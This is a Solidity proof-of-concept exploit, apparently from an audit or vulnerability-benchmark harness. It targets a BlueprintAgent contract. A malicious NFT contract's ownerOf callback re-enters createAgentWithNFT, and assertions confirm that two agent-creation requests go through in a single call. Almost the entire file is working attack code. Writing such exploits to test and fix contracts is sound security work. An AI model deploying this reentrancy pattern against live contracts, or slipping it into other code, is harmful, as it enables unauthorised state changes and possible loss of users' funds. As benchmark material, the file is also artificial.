// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IBlueprintAgent_96_L14_r1 {
    function createAgentWithNFT(
        bytes32 projectId,
        string calldata base64Proposal,
        address privateWorkerAddress,
        string calldata serverURL,
        uint256 tokenId
    ) external returns (bytes32);
}

contract ReentrantNFT_96_L14_r1 {
    IBlueprintAgent_96_L14_r1 public blueprint;
    bytes32 public innerProjectId;
    bytes32 public innerRequestId;
    uint256 public tokenId;
    bool public reentered;
    bool public attackEnabled;

    constructor(address _blueprint) {
        blueprint = IBlueprintAgent_96_L14_r1(_blueprint);
    }

    function setAttack(bytes32 _innerProjectId, uint256 _tokenId) external {
        innerProjectId = _innerProjectId;
        tokenId = _tokenId;
        attackEnabled = true;
        reentered = false;
    }

    function attack(bytes32 outerProjectId, uint256 _tokenId) external returns (bytes32) {
        return blueprint.createAgentWithNFT(outerProjectId, "proposal", address(0), "url", _tokenId);
    }

    function ownerOf(uint256 _tokenId) external returns (address) {
        if (attackEnabled && !reentered && _tokenId == tokenId) {
            reentered = true;
            innerRequestId = blueprint.createAgentWithNFT(innerProjectId, "proposal", address(0), "url", _tokenId);
        }
        return address(this);
    }
}

contract Exploit_96_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        ReentrantNFT_96_L14_r1 nft = new ReentrantNFT_96_L14_r1(address(blueprint));
        _attacker(address(nft));

        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(address(nft));

        bytes32 outerProjectId = bytes32(uint256(0x1111));
        bytes32 innerProjectId = bytes32(uint256(0x2222));
        uint256 tokenId = 1;

        nft.setAttack(innerProjectId, tokenId);

        bytes32 outerReq = nft.attack(outerProjectId, tokenId);
        bytes32 innerReq = nft.innerRequestId();

        assertTrue(outerReq != bytes32(0), "outer request not created");
        assertTrue(innerReq != bytes32(0), "inner reentrant request not created");
        assertTrue(outerReq != innerReq, "same request");

        (, , bytes32[] memory outerDeployments) = blueprint.getProjectInfo(outerProjectId);
        (, , bytes32[] memory innerDeployments) = blueprint.getProjectInfo(innerProjectId);
        assertEq(outerDeployments.length, 1, "outer deployment missing");
        assertEq(innerDeployments.length, 1, "inner deployment missing");
    }
}
